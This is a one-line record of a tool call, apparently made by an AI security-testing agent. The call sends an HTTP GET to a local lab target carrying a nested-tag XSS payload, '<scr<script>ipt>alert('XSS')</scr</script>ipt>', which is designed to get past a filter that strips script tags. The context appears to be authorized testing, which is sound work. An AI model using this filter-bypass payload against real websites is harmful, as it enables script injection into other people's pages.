# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check if \u003cscr\u003cscript\u003eipt\u003e reassembles into executable \u003cscript\u003e after inner tag removal","directly_call_identifier":"nested_tag_bypass_script","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003cscr\u003cscript\u003eipt\u003ealert('XSS')\u003c/scr\u003c/script\u003eipt\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32785/page"}}
```

